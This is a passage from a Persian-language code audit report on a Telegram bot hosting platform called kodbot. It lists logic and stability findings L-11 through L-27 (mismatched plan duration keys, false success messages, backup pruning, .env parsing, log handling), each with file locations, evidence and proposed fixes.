- **راهکار اصلاح:** با تأیید صاحب محصول: یا اعمال قاعده در handle_checkout (رد basic وقتی basic_buy_count>=3 و خرید حرفه‌ای قبلی ثبت نشده؛ بررسی max_buy از روی جدول payments) و ریست شمارنده پس از خرید حرفه‌ای، یا حذف پیام گمراه‌کننده. رفتار فعلی تا تصمیم تغییر نکند.
- **شواهد:** ripgrep: basic_buy_count فقط در schema.py L41 و payments.py L54-L56 و max_buy فقط در config/plans.py.
- **وضعیت اصلاح:** ❌ رفعنشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-11 — مدت 'yearly' در نگاشت نام فارسی نیست؛ متن منو و توضیح فاکتور «yearly» خام نمایش داده می‌شود

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-15, G5-13
- **فایل و محل دقیق:**
  - `kodbot/handlers/commerce/subscription.py` — handle_view_plan L56، handle_checkout L87، handle_pay_now L143
  - `kodbot/handlers/admin/settings.py` — handle_change_plan_price (L101)، handle_edit_price (L113-L128)
- **فایلهای مرتبط دیگر:** `kodbot/config/constants.py`, `kodbot/config/plans.py`, `kodbot/handlers/admin/settings.py`, `kodbot/handlers/routes/admin.py`, `kodbot/services/payments.py`
- **توضیح مشکل:** PLANS از کلید 'yearly' استفاده می‌کند ولی dur_fa (سه بار تکرار) کلید 'annual' دارد؛ پس دکمه «خرید yearly» و توضیح فاکتور «خرید اشتراک yearly» نمایش داده می‌شود. این همان ناسازگاری کلیدی است که باعث یافته‌ی شناخته‌شده‌ی «پلن سالانه ۳۰ روز فعال می‌شود» در payments.py شده است.
  - _جنبهی تکمیلی (G5-13):_ handle_edit_price بدون بررسی، PLANS[plan_key]['subscriptions'][duration] را می‌خواند. برای plan یا duration ناموجود KeyError رخ می‌دهد و پاسخی به مدیر نمی‌رسد. برای plan_key='enterprise' یا 'free' یا دوره‌ای با price=-1 (که handle_change_prices/handle_change_plan_price عمداً پنهان می‌کنند) هم state قیمت ساخته می‌شود. dur_fa کلیدهای quarterly/biannual/annual را دارد، اما PLANS واقعاً monthly و yearly دارد، پس دوره‌ی سالانه با برچسب خام 'yearly' نشان داده می‌شود (این نقشه در routes/admin.py L486 هم تکرار شده).
- **شرایط وقوع:** مشاهده‌ی پلن basic/حرفه‌ای یا خرید سالانه.
- **تأثیر احتمالی:** متن نادرست در UI و فاکتور؛ ریشه‌ی مشترک با باگ مدت سالانه.
- **دلیل قرار گرفتن در سطح عادی:** نمایشی ولی نشانه‌ی ناسازگاری داده‌ای بین ماژول‌ها؛ عادی.
- **راهکار اصلاح:** یک ثابت واحد DURATIONS = {key: (fa_name, days)} در config (مثلاً config/plans.py) با کلید 'yearly' (و نگه داشتن 'annual' برای سازگاری) و استفاده از آن در subscription.py، payments.py، admin/settings.py و routes/admin.py به‌جای چهار کپی dur_fa/dur_days.
- **شواهد:** config/plans.py L66/L97: "yearly": {...}؛ subscription.py L56: `dur_fa = {"monthly": ..., "annual": "یک ساله"}` و `dur_fa.get(dur, dur)`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-12 — پس از ترکیب موفق، state پاک می‌شود ولی پیام از کاربر می‌خواهد «دو ایموجی دیگر بفرست»

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G8-20
- **فایل و محل دقیق:**
  - `kodbot/handlers/fun.py` — handle_emoji_mix_input (L129-L148)
- **فایلهای مرتبط دیگر:** `kodbot/services/content.py`
- **توضیح مشکل:** پیام موفقیت کاربر را به ارسال جفت بعدی دعوت می‌کند اما clear_state(user_id) در L148 اجرا می‌شود و ورودی بعدی به منوی پیش‌فرض می‌رود؛ کامنت یتیم content.py L8 («state رو نگه می‌داریم...») نشان می‌دهد قصد اولیه نگه‌داشتن state بوده. در handle_emoji_to_gif_input برعکس، state حفظ می‌شود.
- **شرایط وقوع:** ارسال جفت ایموجی دوم پس از یک ترکیب موفق.
- **تأثیر احتمالی:** تجربه‌ی کاربری ناسازگار؛ ورودی کاربر نادیده گرفته می‌شود.
- **دلیل قرار گرفتن در سطح عادی:** رفتار ناسازگار جزئی.
- **راهکار اصلاح:** یکی از دو رفتار را یکدست کن: یا در مسیر موفق state حفظ شود (هم‌راستا با emoji_to_gif و کامنت) یا متن پیام اصلاح شود؛ کامنت یتیم content.py حذف شود.
- **شواهد:** L131: '✅ ترکیب {e1}+{e2} آماده شد!\n\nدو ایموجی دیگر بفرست:' و L148: clear_state(user_id).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-13 — اعتبارسنجی zip آپدیت با شناسه‌ی مدیر به‌جای صاحب ربات و از دست رفتن owner_id/admin_direct پس از انقضای staging

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G3-10, G1-17
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/upload.py` — _handle_project_upload (L112-L121، L140، L184)
  - `kodbot/handlers/hosting/upload.py` — _handle_project_upload (L118, L140, L184)
- **فایلهای مرتبط دیگر:** `kodbot/services/hosting/code_analysis.py`
- **توضیح مشکل:** در مسیر فایل تکی validate_project_code با data.get('owner_id', user_id) یعنی صاحب ربات اجرا می‌شود، اما در مسیر zip، prepare_project_from_zip(zip_path, project, user_id) با شناسه‌ی فرستنده (مدیر) اجرا می‌شود؛ بنابراین در آپدیت مستقیم مدیر، mapping کتابخانه‌های اختصاصی و سقف max_code_lines پلنِ مدیر اعمال می‌شود نه صاحب (ممکن است mapping لازم کد صاحب اعمال نشود یا کد بی‌دلیل رد شود). همچنین وقتی staging منقضی است، L118 فقط bot_name و bot_id را نگه می‌دارد و owner_id و admin_direct حذف می‌شوند؛ پس از آن اعتبارسنجی با شناسه‌ی مدیر انجام و برچسب دکمه «ثبت درخواست آپدیت» به‌جای «اعمال آپدیت» نمایش داده می‌شود.
  - _جنبهی تکمیلی (G1-17):_ در جریان آپدیت توسط ادمین، owner_id در state ذخیره می‌شود و مسیر فایل تکی validate_project_code(project, data.get('owner_id', user_id)) را صدا می‌زند، ولی مسیر zip prepare_project_from_zip(zip_path, project, user_id) را با شناسه‌ی ادمین صدا می‌زند؛ همچنین بازسازی staging در L118 کلید owner_id را حذف می‌کند. پس سقف max_code_lines و mapping کتابخانه‌ی اختصاصی ادمین روی کد کاربر اعمال می‌شود.
- **شرایط وقوع:** مدیر روی ربات کاربر «🚀 استقرار جدید» با zip انجام دهد، یا staging در میانه‌ی جریان آپدیت منقضی شود.
- **تأثیر احتمالی:** تبدیل/اعتبارسنجی ناسازگار کد صاحب ربات و رفتار نادرست UI.
- **دلیل قرار گرفتن در سطح عادی:** خطای منطقی محدود در مسیر مدیریتی؛ عادی.
- **راهکار اصلاح:** owner = data.get('owner_id', user_id) یک‌بار محاسبه و در هر دو مسیر (prepare_project_from_zip و validate_project_code) استفاده شود؛ کلیدهای owner_id و admin_direct در فیلتر L118 حفظ شوند.
- **شواهد:** upload.py L118: data = {k: v for k, v in data.items() if k in ('bot_name', 'bot_id')}؛ L140: prepare_project_from_zip(zip_path, project, user_id)؛ L184: validate_project_code(project, data.get('owner_id', user_id), only=[file_name])؛ services/hosting/code_analysis.py validate_project_code از _load_user_lib_mappings(user_id) و پلن همان user_id استفاده می‌کند.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-14 — /help دستورات /stats، /invite و /support را معرفی می‌کند که هیچ‌جا پیاده‌سازی نشده‌اند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-18
- **فایل و محل دقیق:**
  - `kodbot/handlers/router.py` — handle_message شاخه /help (L106-L118)
- **توضیح مشکل:** متن راهنما سه دستور را معرفی می‌کند ولی router فقط /start، /help و /menu را می‌شناسد؛ این دستورات به stateها و در نهایت به پیام پیش‌فرض «از منوی زیر انتخاب کنید» یا حتی به‌عنوان ورودی state جاری (مثلاً موضوع تیکت) مصرف می‌شوند.
- **شرایط وقوع:** کاربر یکی از دستورات معرفی‌شده را بفرستد.
- **تأثیر احتمالی:** رفتار ناسازگار با مستندات داخل ربات؛ در ترکیب با یافته‌ی ۰۶ ممکن است متن دستور به‌عنوان داده ثبت شود.
- **دلیل قرار گرفتن در سطح عادی:** ناسازگاری جزئی رفتار؛ «عادی».
- **راهکار اصلاح:** یا این سه دستور به هندلرهای موجود نگاشت شوند (my_profile، my_invite، ticket_menu؛ فقط route به هندلر موجود) یا از متن راهنما حذف شوند. پیشنهاد: نگاشت، چون قابلیت‌ها موجودند (انتخاب نهایی با هماهنگ‌کننده).
- **شواهد:** router.py L113-L115: "• /stats - آمار شما\n" "• /invite - لینک دعوت\n" "• /support - تیکت پشتیبانی". ripgrep "/stats"|"/invite"|"/support" در kodbot: هیچ نتیجه‌ای جز همین متن.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-15 — پاسخ ادمین به تیکت ناموجود: state با user_id=0 ساخته می‌شود و به ادمین «پاسخ ارسال شد» گفته می‌شود

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-19
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/admin.py` — route_callback admin_reply_ticket (L238-L243) و route_state admin_reply_ticket (L510-L521)
- **توضیح مشکل:** اگر تیکت وجود نداشته باشد (حذف یا شناسه‌ی اشتباه)، state با user_id=0 تنظیم می‌شود؛ در مرحله‌ی بعد UPDATE روی هیچ ردیفی اثر ندارد، send_message(0, ...) شکست می‌خورد و با این حال «✅ پاسخ ارسال شد» نمایش داده می‌شود. وضعیت closed تیکت هم بررسی نمی‌شود.
- **شرایط وقوع:** کلیک روی دکمه‌ی قدیمی یا شناسه‌ی نامعتبر توسط ادمین.
- **تأثیر احتمالی:** گزارش موفقیت نادرست به ادمین و از دست رفتن پاسخ.
- **دلیل قرار گرفتن در سطح عادی:** خطای جزئی در حالت خاص؛ «عادی».
- **راهکار اصلاح:** در شاخه‌ی callback اگر تیکت یافت نشد answer_callback با پیام خطا و عدم تنظیم state؛ در state بررسی rowcount UPDATE و نتیجه‌ی ارسال.
- **شواهد:** admin.py L240-L242: t = conn.execute("SELECT user_id FROM tickets WHERE id=?", (ticket_id,)).fetchone(); set_state(user_id, "admin_reply_ticket", {"ticket_id": ticket_id, "user_id": t["user_id"] if t else 0}). L512-L520: target_user_id = state["data"]["user_id"]; ... send_message(target_user_id, ...); send_message(chat_id, "✅ پاسخ ارسال شد.").
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-16 — پیش‌نمایش پروژه فایل را ارسال نمی‌کند ولی پیام «ارسال شد» می‌دهد و فایل در LOGS_DIR باقی می‌ماند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-09
- **فایل و محل دقیق:**
  - `kodbot/handlers/web/projects.py` — handle_web_preview (L205-L258)
- **توضیح مشکل:** تابع HTML کامل را می‌سازد و در LOGS_DIR/web_preview_{project_id}.html می‌نویسد، اما هیچ sendDocument انجام نمی‌دهد؛ فقط پیامی می‌فرستد که «فایل HTML به شما ارسال شد». فایل هرگز حذف نمی‌شود و روی Volume (پوشه‌ی bot_logs) انباشته می‌شود. همچنین این تنها مسیری است که از fallback ستون‌های html_code استفاده می‌کند.
- **شرایط وقوع:** کاربر روی «👁 پیش‌نمایش» (web_preview) می‌زند.
- **تأثیر احتمالی:** قابلیت پیش‌نمایش کار وعده‌داده‌شده را نمی‌کند؛ فایل‌های بی‌استفاده روی دیسک.
- **دلیل قرار گرفتن در سطح عادی:** رفتار نادرست در مسیر غیرحساس؛ عادی.
- **راهکار اصلاح:** فایل را با send_document (یا از حافظه با BytesIO) برای کاربر ارسال و سپس حذف کنید، یا متن پیام را با رفتار واقعی هماهنگ کنید؛ ساخت HTML را در یک helper مشترک با handle_web_download_html قرار دهید (G6-11).
- **شواهد:** harness: cb('web_edit_project:1') سپس cb('web_preview') → متدهای API: ['answerCallbackQuery','editMessageText','answerCallbackQuery','sendMessage'] (بدون sendDocument)؛ فایل 'web_preview_1.html' در LOGS_DIR باقی ماند.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-17 — دانلود ZIP/HTML از fallback ستون‌های اصلی (html_code/css_code/js_code و project_name) استفاده نمی‌کند — ناسازگار با پیش‌نمایش

- **دسته:** منطقی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G6-11
- **فایل و محل دقیق:**
  - `kodbot/handlers/web/projects.py` — handle_web_download_zip (L304-L313)، handle_web_download_html (L328-L339)، handle_web_download_preview (L356-L359) در مقابل handle_web_preview (L225-L228)
- **فایلهای مرتبط دیگر:** `kodbot/db/schema.py`
- **توضیح مشکل:** پروژه‌هایی که پیش از migration ساخته شده‌اند (ستون‌های html/css/js/name با DEFAULT '' اضافه شده‌اند — schema.py L400-L411) محتوا را فقط در html_code/css_code/js_code و نام را در project_name دارند. پیش‌نمایش fallback دارد، اما دانلود ZIP/HTML و پیش‌نمایش متنی فقط ستون‌های جدید را می‌خوانند و فایل خالی با عنوان/کپشن خالی ('📄 .html') تحویل می‌دهند.
- **شرایط وقوع:** دانلود پروژه‌ای که قبل از اضافه شدن ستون‌های html/css/js/name ساخته شده است.
- **تأثیر احتمالی:** کاربر فایل خالی دریافت می‌کند در حالی که داده در DB موجود است.
- **دلیل قرار گرفتن در سطح عادی:** ناسازگاری داده در حالت خاص (داده‌ی قدیمی)؛ عادی.
- **راهکار اصلاح:** یک helper واحد _project_code(proj) که (name, html, css, js) را با fallback برمی‌گرداند و همه‌ی مسیرهای preview/download از آن استفاده کنند؛ در فاز بعد یک migration یک‌باره که ستون‌های خالی جدید را از ستون‌های اصلی پر کند.
- **شواهد:** کد: `zf.writestr("index.html", proj["html"] or "")` و `<title>{proj['name']}</title>` در مقابل `proj_html = proj["html"] if proj["html"] else proj["html_code"]`؛ schema.py L405-L411: `ALTER TABLE web_projects ADD COLUMN html TEXT DEFAULT ''`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-18 — send_broadcast برخلاف _broadcast_to_all_users به کاربران مسدود هم پیام می‌فرستد

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G8-18
- **فایل و محل دقیق:**
  - `kodbot/services/broadcast.py` — send_broadcast (L14-L16)
- **توضیح مشکل:** کوئری 'SELECT user_id FROM users' شرط is_blocked=0 ندارد؛ اعلان چالش جدید (routes/admin.py L606-L609) به کاربران مسدود هم می‌رسد.
- **شرایط وقوع:** ساخت چالش جدید توسط مدیر.
- **تأثیر احتمالی:** رفتار ناسازگار و پیام به کاربران مسدود.
- **دلیل قرار گرفتن در سطح عادی:** ناسازگاری جزئی بین دو مسیر همگانی.
- **راهکار اصلاح:** send_broadcast به _broadcast_to_all_users (پس از اصلاح G8-13) تفویض شود تا یک پیاده‌سازی واحد با فیلتر is_blocked=0 باقی بماند.
- **شواهد:** L16: users = conn.execute('SELECT user_id FROM users').fetchall() در برابر L53: 'SELECT user_id FROM users WHERE is_blocked=0'.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-19 — استخراج ایموجی دنباله‌های ZWJ و keycap را اشتباه تجزیه می‌کند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G8-19
- **فایل و محل دقیق:**
  - `kodbot/services/emoji.py` — _extract_emojis (L56-L76), _emoji_codepoint (L8-L14)
- **توضیح مشکل:** پس از ZWJ (U+200D) کاراکتر بعدی به دنباله افزوده نمی‌شود، پس 👨‍👩‍👧 سه ایموجی جدا می‌شود؛ برای 1️⃣ رقم اول حذف و '️⃣' برگردانده می‌شود و _emoji_codepoint آن را 'fe0f' می‌دهد. کامنت L63 «ZWJ sequences» گمراه‌کننده است.
- **شرایط وقوع:** ارسال ایموجی خانواده/حرفه‌ها یا keycap.
- **تأثیر احتمالی:** ترکیب/GIF اشتباه یا پیام «پیدا نشد».
- **دلیل قرار گرفتن در سطح عادی:** خطای محدود روی ورودی غیرمعمول در قابلیت سرگرمی.
- **راهکار اصلاح:** در حلقه، پس از ZWJ کاراکتر بعدی را هم مصرف کن و ارقام/#/* که بعدشان FE0F/20E3 می‌آید را شروع دنباله بدان؛ کامنت را اصلاح کن.
- **شواهد:** Harness: _extract_emojis('👨‍👩‍👧 1️⃣ ❤️') → ['👨\u200d','👩\u200d','👧','️⃣','❤️']؛ _emoji_codepoint('1️⃣') → 'fe0f'.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-20 — هرس بکاپ بدون توجه به نوع؛ بکاپ‌های دیتابیس آخرین بکاپ کد را حذف می‌کنند و بازیابی فایل‌های گم‌شده در «استقرار دوباره» از کار می‌افتد

- **دسته:** منطقی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G1-14
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/backups.py` — prune_bot_backups (L90-L99)؛ _latest_code_backup (L158-L166)
- **توضیح مشکل:** prune_bot_backups فقط BOT_BACKUPS_KEEP=5 بکاپ آخر را بدون توجه به kind نگه می‌دارد. عملیات ریست/حذف/جایگزینی دیتابیس هر کدام یک بکاپ 'db' می‌سازند؛ پس از ۵ عملیات، بکاپ 'code' (ساخته‌شده هنگام تأیید استقرار) حذف می‌شود و _restore_missing_manifest_files دیگر منبعی برای بازگرداندن فایل‌های گم‌شده ندارد.
- **شرایط وقوع:** ۵ عملیات دیتابیس پس از آخرین استقرار/آپدیت، سپس گم شدن فایل کد و «🔁 استقرار دوباره».
- **تأثیر احتمالی:** شکست بازیابی خودکار و پیام «فایل ربات روی سرور پیدا نشد».
- **دلیل قرار گرفتن در سطح عادی:** خطای منطقی محدود در مسیر بازیابی = عادی.
- **راهکار اصلاح:** هرس جداگانه برای هر نوع (حداقل آخرین بکاپ حاوی code همیشه حفظ شود).
- **شواهد:** L92-L98 'SELECT id, path FROM bot_backups WHERE bot_id=? ORDER BY id DESC' و حذف rows[keep:]؛ databases.py L173 و L248 'create_bot_backup(bot_id, reason, db=True)'؛ L164 '_latest_code_backup' فقط kind شامل code.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-21 — «ریست دیتابیس» برخی جدول‌های کاربر را خالی نمی‌کند ولی موفق گزارش می‌دهد

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G2-08
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/databases.py` — _reset_sqlite_file (L64-L102، به‌ویژه L73 و L76-L78)
- **توضیح مشکل:** هر جدولی که نامش با '<نام جدول مجازی>_' شروع شود به‌عنوان جدول سایه رد می‌شود؛ پس جدول عادی کاربر مثل docs_users کنار جدول مجازی docs پاک نمی‌شود. همچنین DELETE تریگرهای AFTER DELETE دیتابیس کاربر را اجرا می‌کند و ممکن است جدول‌هایی را که قبلاً در همین حلقه خالی شده‌اند دوباره پر کند.
- **شرایط وقوع:** دیتابیس ربات جدول مجازی FTS/RTree و جدولی با پیشوند هم‌نام داشته باشد، یا تریگر DELETE که در جدول دیگری INSERT می‌کند.
- **تأثیر احتمالی:** داده‌ای که کاربر خواسته پاک شود باقی می‌ماند در حالی که پیام موفقیت نمایش داده می‌شود.
- **دلیل قرار گرفتن در سطح عادی:** رفتار نادرست در حالت خاص روی دیتابیس خود کاربر، بدون اثر امنیتی → عادی.
- **راهکار اصلاح:** جدول‌های سایه با `PRAGMA table_list` (ستون type='shadow'، SQLite ≥ 3.37) یا با پسوندهای شناخته‌شده‌ی هر ماژول (fts3/4: _content,_segments,_segdir,_docsize,_stat؛ fts5: _data,_idx,_content,_docsize,_config؛ rtree: _node,_rowid,_parent) تشخیص داده شوند. برای تریگرها: پیش از DELETE، تعریف تریگرها از sqlite_master خوانده و DROP شوند و پس از DELETE همان SQL دوباره اجرا شود (همه داخل همان تراکنش BEGIN IMMEDIATE).
- **شواهد:** اجرای پویا: دیتابیس با `CREATE VIRTUAL TABLE docs USING fts5(body)` و `docs_users` (۱ ردیف) و `plain` → پس از _reset_sqlite_file: docs_users=1 ردیف، plain=0. دیتابیس با تریگر `AFTER DELETE ON b BEGIN INSERT INTO a ...` → پس از ریست جدول a: [(1, 'audit:9')].
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-22 — ترتیب نادرست unescape در مقدار دوکوتیشنی .env

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G2-09
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/env_vars.py` — parse_env_text (L60-L64)
- **توضیح مشکل:** ابتدا `\n` به newline تبدیل می‌شود و بعد `\\` به `\`؛ پس رشته‌ی `"C:\\new"` (بک‌اسلش escape‌شده و سپس n) به `C:\` + newline + `ew` تبدیل می‌شود به‌جای `C:\new`.
- **شرایط وقوع:** مقدار دوکوتیشنی که شامل `\\` قبل از n باشد (مسیر ویندوز، regex، رشته‌ی JSON).
- **تأثیر احتمالی:** مقدار متغیر محیطی ربات بی‌صدا خراب ذخیره می‌شود.
- **دلیل قرار گرفتن در سطح عادی:** خطای محدود روی ورودی غیرمعمول → عادی.
- **راهکار اصلاح:** unescape تک‌گذره با re.sub(r'\\([\\"n])', ...) یا نگاشت دنباله‌ها، به‌طوری که `\\` اول مصرف شود.
- **شواهد:** اجرای پویا: ورودی خط `A="C:<bs><bs>new<bs><bs>path"` (<bs> = یک کاراکتر بک‌اسلش) → مقدار خروجی `C:<bs><newline>ew<bs>path` (repr پایتون: 'C:\\\new\\path')؛ انتظار: `C:<bs>new<bs>path`. علت: L64 ابتدا replace('\\n', '\n') و سپس replace('\\\\', '\\').
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-23 — لاگ ربات در هر (ری)استارت با حالت 'w' بازنویسی می‌شود؛ traceback علت کرش از بین می‌رود

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G1-08
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/process.py` — start_bot_process (L111-L112)
- **توضیح مشکل:** open(log_file, 'w') فایل را خالی می‌کند. وقتی watchdog پس از کرش ربات را بالا می‌آورد، خروجی و traceback کرش قبلی بلافاصله پاک می‌شود و «📋 مشاهده لاگ» فقط خروجی اجرای جدید را نشان می‌دهد، در حالی که پیام watchdog کاربر را به بررسی کد ارجاع می‌دهد.
- **شرایط وقوع:** هر auto-restart یا ری‌استارت دستی پس از کرش.
- **تأثیر احتمالی:** عدم امکان عیب‌یابی کرش‌های پراکنده.
- **دلیل قرار گرفتن در سطح عادی:** رفتار ناسازگار در حالت خاص بدون از دست رفتن داده‌ی اصلی = عادی.
- **راهکار اصلاح:** باز کردن با 'a' و نوشتن خط جداکننده‌ی شروع اجرا، یا چرخاندن فایل قبلی به bot_<id>.log.1 پیش از شروع (همراه با سقف حجم؛ G1-09).
- **شواهد:** هارنس: bot_1.log با محتوای 'Traceback ... crash reason XYZ' ساخته شد؛ پس از start_bot_process محتوا '' بود.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-24 — مانیتور منابع با pid کهنه داده‌ی پروسه‌ی دیگر را «فعال» نشان می‌دهد و CPU همیشه 0 است

- **دسته:** منطقی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G1-15
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/process.py` — get_bot_resources (L197-L225)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/hosting/bots.py`
- **توضیح مشکل:** pid از DB بدون بررسی وضعیت ربات و هویت پروسه خوانده می‌شود؛ برای ربات error (pid کهنه، G1-02) حافظه‌ی هر پروسه‌ای که آن pid را دارد گزارش و وضعیت «فعال» نمایش داده می‌شود. مقدار cpu همیشه ثابت 0 است و در UI به‌صورت «⚡ پردازنده: 0%» نمایش می‌یابد. except بدون نوع (L219).
- **شرایط وقوع:** callback bot_monitor:<id> توسط صاحب ربات.
- **تأثیر احتمالی:** اطلاعات نادرست به کاربر؛ نشت جزئی اطلاعات مصرف حافظه‌ی پروسه‌ی دیگر.
- **دلیل قرار گرفتن در سطح عادی:** داده‌ی نادرست در قابلیت غیرحساس = عادی.
- **راهکار اصلاح:** استفاده از bot_processes/poll برای زنده بودن و اعتبارسنجی هویت pid (همان helper اصلاح G1-02)؛ یا محاسبه‌ی واقعی CPU از /proc/<pid>/stat یا حذف فیلد CPU از نمایش؛ except Exception.
- **شواهد:** L201-L209 خواندن pid، L211-L218 خواندن /proc/{pid}/status و بازگرداندن 'status': 'فعال'؛ L218 'cpu': 0.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-25 — فایل‌های ZIP بازبینی scraper برای درخواست‌های ردشده/بی‌پاسخ هرگز حذف نمی‌شوند و رد کردن وضعیت را بررسی نمی‌کند

- **دسته:** پایداری | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-18
- **فایل و محل دقیق:**
  - `kodbot/handlers/web/tools.py` — handle_web_scrape_url_input (L177-L179)، handle_scrape_reject (L268-L289)؛ handlers/routes/web.py scrape_reject_reason (L254-L266)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/routes/web.py`
- **توضیح مشکل:** فایل scrape_review_*.zip روی Volume نوشته و فقط در مسیر approve حذف می‌شود. مسیر رد (scrape_reject_reason) فایل را حذف نمی‌کند و درخواست‌های pending بی‌پاسخ هم هیچ پاک‌سازی ندارند. همچنین handle_scrape_reject و state handler وضعیت فعلی را بررسی نمی‌کنند؛ رد یک درخواست 'done' آن را 'rejected' می‌کند (و طبق G6-03 سهمیه‌ی روزانه‌ی کاربر را برمی‌گرداند).
- **شرایط وقوع:** رد درخواست توسط ادمین یا بی‌پاسخ ماندن درخواست‌ها؛ زدن دکمه‌ی رد روی درخواست قبلاً تأییدشده.
- **تأثیر احتمالی:** رشد بی‌پایان فایل‌ها روی دیسک (با G6-03 سریع)، ناسازگاری وضعیت درخواست.
- **دلیل قرار گرفتن در سطح عادی:** نشت منبع و ناسازگاری در شرایط خاص؛ عادی.
- **راهکار اصلاح:** در مسیر رد: `UPDATE ... SET status='rejected' WHERE id=? AND status='pending'` و حذف zip_path در صورت rowcount=1؛ پاک‌سازی دوره‌ای (مثلاً در weekly scheduler یا cleanup_old_staging) برای scrape_review_* قدیمی‌تر از N روز و علامت‌گذاری درخواست‌های مربوط.
- **شواهد:** ripgrep: unlink فقط در tools.py L170 (تحویل خودکار) و L261 (approve)؛ routes/web.py L258: `UPDATE scrape_requests SET status='rejected' WHERE id=?` بدون شرط status و بدون حذف فایل.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-26 — فایل‌های render_*.html لاگ ادمین هرگز حذف نمی‌شوند

- **دسته:** پایداری | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G1-13, G5-15
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/logs.py` — _send_bot_log_html (L101-L105)
  - `kodbot/handlers/admin/bots.py` — handle_admin_view_bot_log (L150-L159)؛ ریشه در services/hosting/logs._send_bot_log_html (L101-L105)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/admin/bots.py`
- **توضیح مشکل:** هر درخواست لاگ HTML ادمین یک فایل با نام یکتا در LOGS_DIR می‌سازد و پس از ارسال پاک نمی‌شود؛ هیچ پاک‌سازی دیگری برای الگوی render_ وجود ندارد.
  - _جنبهی تکمیلی (G5-15):_ _send_bot_log_html فایل HTML را با نام یکتا (md5 نام + زمان) در LOGS_DIR می‌سازد، ارسال می‌کند و هرگز حذف نمی‌کند. هیچ کار پاک‌سازی هم برای render_* وجود ندارد (grep). برعکس، handle_stats_dashboard فایل موقتش را حذف می‌کند.
- **شرایط وقوع:** هر بار مشاهده‌ی لاگ HTML از پنل ادمین.
- **تأثیر احتمالی:** انباشت تدریجی فایل در Volume.
- **دلیل قرار گرفتن در سطح عادی:** نشت کوچک دیسک در مسیر ادمین = عادی.
- **راهکار اصلاح:** حذف فایل در finally پس از send_document (یا نوشتن در فایل موقت tempfile).
- **شواهد:** L102-L105 ساخت html_path و return send_document(...) بدون unlink؛ ripgrep 'render_' فقط در همین تابع.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-27 — نبود چرخش لاگ؛ رسیدن لاگ به RLIMIT_FSIZE=200MB باعث خطای نوشتن در خود ربات می‌شود

- **دسته:** پایداری | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G1-09
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/process.py` — start_bot_process (L111-L112, L142, L154-L155)
- **فایلهای مرتبط دیگر:** `kodbot/tasks/watchdog.py`
